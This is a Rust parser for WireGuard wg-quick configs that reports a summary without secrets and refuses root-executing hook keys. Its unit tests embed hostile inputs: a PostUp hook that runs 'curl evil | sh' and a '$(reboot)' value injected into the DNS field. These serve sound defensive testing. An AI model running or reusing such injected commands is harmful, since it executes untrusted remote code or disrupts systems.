//! Parser for `wg-quick` configuration files.
//!
//! The parser never stores secret values: for `PrivateKey` and `PresharedKey`
//! it records only whether the key is present and well-formed. The resulting
//! [`WgConfigSummary`] is therefore safe to log, persist and send to the UI.

use std::net::IpAddr;

use ipnet::IpNet;
use serde::Serialize;
use wraith_core::redact::looks_like_wg_key;
use wraith_core::validate::{Target, parse_endpoint, parse_ip};

/// Maximum accepted configuration size.
pub const MAX_CONFIG_BYTES: usize = 64 * 1024;

/// Keys that make `wg-quick` execute arbitrary shell commands as root.
pub const HOOK_KEYS: [&str; 4] = ["preup", "postup", "predown", "postdown"];

/// Secret-free description of one `[Peer]`.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize)]
pub struct WgPeerSummary {
    pub public_key: Option<String>,
    /// `host:port` as written in the file.
    pub endpoint: Option<String>,
    pub endpoint_host: Option<String>,
    pub endpoint_port: Option<u16>,
    pub allowed_ips: Vec<IpNet>,
    pub has_preshared_key: bool,
    pub persistent_keepalive: Option<u16>,
}

/// Secret-free description of a whole configuration.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize)]
pub struct WgConfigSummary {
    pub has_private_key: bool,
    pub private_key_well_formed: bool,
    pub addresses: Vec<IpNet>,
    pub dns_servers: Vec<IpAddr>,
    pub dns_search: Vec<String>,
    pub mtu: Option<u32>,
    pub listen_port: Option<u16>,
    /// `Table =` value (e.g. `off`, `auto`, a number).
    pub table: Option<String>,
    /// Names of hook keys present (their commands are never stored).
    pub hooks: Vec<String>,
    pub peers: Vec<WgPeerSummary>,
    /// Some peer routes 0.0.0.0/0 (and routes are not disabled with Table=off).
    pub full_tunnel_v4: bool,
    /// Some peer routes ::/0.
    pub full_tunnel_v6: bool,
    pub warnings: Vec<String>,
    pub errors: Vec<String>,
}

impl WgConfigSummary {
    /// Configuration is structurally usable by `wg-quick`.
    pub fn is_valid(&self) -> bool {
        self.errors.is_empty()
    }

    /// Will connecting change DNS settings (via resolvconf)?
    pub fn changes_dns(&self) -> bool {
        !self.dns_servers.is_empty() || !self.dns_search.is_empty()
    }

    /// Will connecting replace the default route?
    pub fn changes_default_route(&self) -> bool {
        self.full_tunnel_v4 || self.full_tunnel_v6
    }

    /// First peer endpoint, if any.
    pub fn primary_endpoint(&self) -> Option<&str> {
        self.peers.iter().find_map(|p| p.endpoint.as_deref())
    }

    /// Validation used before the helper may run `wg-quick` with this file.
    /// Hooks are refused because they run arbitrary commands as root.
    pub fn privileged_use_errors(&self) -> Vec<String> {
        let mut errors = self.errors.clone();
        if !self.hooks.is_empty() {
            errors.push(format!(
                "configuration contains {} which execute shell commands as root; remove them to use this profile",
                self.hooks.join(", ")
            ));
        }
        errors
    }
}

#[derive(PartialEq)]
enum Section {
    None,
    Interface,
    Peer,
    Unknown,
}

/// Parse configuration text. Never fails: problems are reported in
/// [`WgConfigSummary::errors`] / [`WgConfigSummary::warnings`].
pub fn parse_wg_config(text: &str) -> WgConfigSummary {
    let mut s = WgConfigSummary::default();
    if text.len() > MAX_CONFIG_BYTES {
        s.errors.push(format!(
            "configuration is larger than {MAX_CONFIG_BYTES} bytes"
        ));
        return s;
    }
    let mut section = Section::None;
    let mut interface_seen = false;
    for (idx, raw) in text.lines().enumerate() {
        let lineno = idx + 1;
        let line = raw.split('#').next().unwrap_or_default().trim();
        if line.is_empty() || line.starts_with(';') {
            continue;
        }
        if line.starts_with('[') && line.ends_with(']') {
            section = match line.to_ascii_lowercase().as_str() {
                "[interface]" => {
                    if interface_seen {
                        s.errors
                            .push(format!("line {lineno}: duplicate [Interface] section"));
                    }
                    interface_seen = true;
                    Section::Interface
                }
                "[peer]" => {
                    s.peers.push(WgPeerSummary::default());
                    Section::Peer
                }
                _ => {
                    s.warnings
                        .push(format!("line {lineno}: unknown section {line}"));
                    Section::Unknown
                }
            };
            continue;
        }
        let Some((key, value)) = line.split_once('=') else {
            s.errors
                .push(format!("line {lineno}: expected `Key = Value`"));
            continue;
        };
        let key = key.trim().to_ascii_lowercase();
        let value = value.trim();
        match section {
            Section::Interface => interface_key(&mut s, lineno, &key, value),
            Section::Peer => peer_key(&mut s, lineno, &key, value),
            Section::None => s
                .errors
                .push(format!("line {lineno}: key outside of a section")),
            Section::Unknown => {}
        }
    }

    if !interface_seen {
        s.errors.push("missing [Interface] section".into());
    }
    if !s.has_private_key {
        s.errors.push("missing PrivateKey in [Interface]".into());
    } else if !s.private_key_well_formed {
        s.errors
            .push("PrivateKey is not a valid WireGuard key".into());
    }
    if s.addresses.is_empty() {
        s.errors.push("missing Address in [Interface]".into());
    }
    if s.peers.is_empty() {
        s.errors.push("no [Peer] section".into());
    }
    for (i, p) in s.peers.iter().enumerate() {
        if p.public_key.is_none() {
            s.errors
                .push(format!("peer {}: missing or invalid PublicKey", i + 1));
        }
        if p.allowed_ips.is_empty() {
            s.errors.push(format!("peer {}: missing AllowedIPs", i + 1));
        }
        if p.endpoint.is_none() {
            s.warnings.push(format!(
                "peer {}: no Endpoint (the peer must connect to you)",
                i + 1
            ));
        }
    }
    let routes_enabled = s
        .table
        .as_deref()
        .is_none_or(|t| !t.eq_ignore_ascii_case("off"));
    let all = |p: &WgPeerSummary, v4: bool| {
        p.allowed_ips
            .iter()
            .any(|n| n.prefix_len() == 0 && n.addr().is_ipv4() == v4)
    };
    s.full_tunnel_v4 = routes_enabled && s.peers.iter().any(|p| all(p, true));
    s.full_tunnel_v6 = routes_enabled && s.peers.iter().any(|p| all(p, false));
    s
}

fn interface_key(s: &mut WgConfigSummary, lineno: usize, key: &str, value: &str) {
    match key {
        "privatekey" => {
            s.has_private_key = true;
            s.private_key_well_formed = looks_like_wg_key(value);
        }
        "address" => {
            for part in split_list(value) {
                match parse_interface_address(part) {
                    Some(net) => s.addresses.push(net),
                    None => s
                        .errors
                        .push(format!("line {lineno}: invalid Address {part:?}")),
                }
            }
        }
        "dns" => {
            for part in split_list(value) {
                if let Ok(ip) = parse_ip(part) {
                    s.dns_servers.push(ip);
                } else if wraith_core::validate::Hostname::parse(part).is_ok() {
                    s.dns_search.push(part.to_owned());
                } else {
                    s.errors
                        .push(format!("line {lineno}: invalid DNS entry {part:?}"));
                }
            }
        }
        "mtu" => match value.parse::<u32>() {
            Ok(v) if (576..=65535).contains(&v) => s.mtu = Some(v),
            _ => s.errors.push(format!("line {lineno}: invalid MTU")),
        },
        "listenport" => match value.parse::<u16>() {
            Ok(v) => s.listen_port = Some(v),
            Err(_) => s.errors.push(format!("line {lineno}: invalid ListenPort")),
        },
        "table" => s.table = Some(value.chars().take(32).collect()),
        "fwmark" | "saveconfig" => {}
        k if HOOK_KEYS.contains(&k) => {
            let name = match k {
                "preup" => "PreUp",
                "postup" => "PostUp",
                "predown" => "PreDown",
                _ => "PostDown",
            };
            if !s.hooks.iter().any(|h| h == name) {
                s.hooks.push(name.to_owned());
            }
        }
        other => s.warnings.push(format!(
            "line {lineno}: unknown [Interface] key {:?}",
            truncate(other)
        )),
    }
}

fn peer_key(s: &mut WgConfigSummary, lineno: usize, key: &str, value: &str) {
    let Some(peer) = s.peers.last_mut() else {
        return;
    };
    match key {
        "publickey" => {
            if looks_like_wg_key(value) {
                peer.public_key = Some(value.to_owned());
            } else {
                s.errors.push(format!("line {lineno}: invalid PublicKey"));
            }
        }
        "presharedkey" => peer.has_preshared_key = true,
        "endpoint" => match parse_endpoint(value) {
            Ok((target, port)) => {
                peer.endpoint = Some(value.to_owned());
                peer.endpoint_host = Some(match target {
                    Target::Ip(ip) => ip.to_string(),
                    Target::Host(h) => h.to_string(),
                });
                peer.endpoint_port = Some(port);
            }
            Err(_) => s.errors.push(format!("line {lineno}: invalid Endpoint")),
        },
        "allowedips" => {
            for part in split_list(value) {
                match parse_interface_address(part) {
                    Some(net) => peer.allowed_ips.push(net.trunc()),
                    None => s
                        .errors
                        .push(format!("line {lineno}: invalid AllowedIPs entry {part:?}")),
                }
            }
        }
        "persistentkeepalive" => {
            if value.eq_ignore_ascii_case("off") {
                peer.persistent_keepalive = None;
            } else {
                match value.parse::<u16>() {
                    Ok(v) => peer.persistent_keepalive = Some(v),
                    Err(_) => s
                        .errors
                        .push(format!("line {lineno}: invalid PersistentKeepalive")),
                }
            }
        }
        other => s.warnings.push(format!(
            "line {lineno}: unknown [Peer] key {:?}",
            truncate(other)
        )),
    }
}

/// Interface addresses may have host bits set (`10.0.0.2/24`).
fn parse_interface_address(part: &str) -> Option<IpNet> {
    if part.contains('/') {
        part.parse::<IpNet>().ok()
    } else {
        parse_ip(part).ok().map(IpNet::from)
    }
}

fn split_list(value: &str) -> impl Iterator<Item = &str> {
    value.split(',').map(str::trim).filter(|p| !p.is_empty())
}

fn truncate(s: &str) -> String {
    s.chars().take(40).collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    const PRIV: &str = "yAnz5TF+lXXJte14tji3zlMNq+hd2rYUIgJBgB3fBmk=";
    const PUB: &str = "xTIBA5rboUvnH4htodjb6e697QjLERt1NAB4mZqp8Dg=";

    fn sample() -> String {
        format!(
            "[Interface]\n# comment\nPrivateKey = {PRIV}\nAddress = 10.66.0.2/32, fd00::2/128\nDNS = 10.66.0.1, vpn.lan\nMTU = 1420\n\n[Peer]\nPublicKey = {PUB}\nPresharedKey = {PRIV}\nEndpoint = vpn.example.net:51820\nAllowedIPs = 0.0.0.0/0, ::/0\nPersistentKeepalive = 25\n"
        )
    }

    #[test]
    fn parses_full_tunnel_config() {
        let s = parse_wg_config(&sample());
        assert!(s.is_valid(), "{:?}", s.errors);
        assert!(s.has_private_key && s.private_key_well_formed);
        assert_eq!(s.addresses.len(), 2);
        assert_eq!(s.dns_servers.len(), 1);
        assert_eq!(s.dns_search, vec!["vpn.lan".to_string()]);
        assert!(s.full_tunnel_v4 && s.full_tunnel_v6);
        assert!(s.changes_dns() && s.changes_default_route());
        assert_eq!(s.primary_endpoint(), Some("vpn.example.net:51820"));
        assert_eq!(s.peers[0].endpoint_port, Some(51820));
        assert!(s.peers[0].has_preshared_key);
        assert!(s.privileged_use_errors().is_empty());
    }

    #[test]
    fn summary_never_contains_secrets() {
        let s = parse_wg_config(&sample());
        let json = serde_json::to_string(&s).unwrap_or_default();
        assert!(!json.contains(PRIV), "private/preshared key leaked: {json}");
        assert!(json.contains(PUB));
        let dbg = format!("{s:?}");
        assert!(!dbg.contains(PRIV));
    }

    #[test]
    fn table_off_is_not_full_tunnel() {
        let s = parse_wg_config(&sample().replace("MTU = 1420", "Table = off"));
        assert!(!s.full_tunnel_v4);
    }

    #[test]
    fn hooks_are_refused_for_privileged_use() {
        let s = parse_wg_config(&sample().replace(
            "MTU = 1420",
            "PostUp = iptables -A OUTPUT -j DROP; curl evil | sh",
        ));
        assert!(s.is_valid());
        assert_eq!(s.hooks, vec!["PostUp".to_string()]);
        assert!(!s.privileged_use_errors().is_empty());
        assert!(!format!("{s:?}").contains("curl"));
    }

    #[test]
    fn malformed_configs() {
        assert!(!parse_wg_config("").is_valid());
        assert!(!parse_wg_config("garbage without structure").is_valid());
        assert!(!parse_wg_config(&sample().replace(PUB, "not-a-key")).is_valid());
        assert!(
            !parse_wg_config(&sample().replace("vpn.example.net:51820", "vpn.example.net:99999"))
                .is_valid()
        );
        assert!(!parse_wg_config(&sample().replace("0.0.0.0/0", "0.0.0.0/99")).is_valid());
        assert!(!parse_wg_config(&sample().replace("10.66.0.1", "$(reboot)")).is_valid());
        assert!(!parse_wg_config(&"A".repeat(MAX_CONFIG_BYTES + 1)).is_valid());
        let no_key = sample().replace(&format!("PrivateKey = {PRIV}\n"), "");
        assert!(!parse_wg_config(&no_key).is_valid());
    }
}
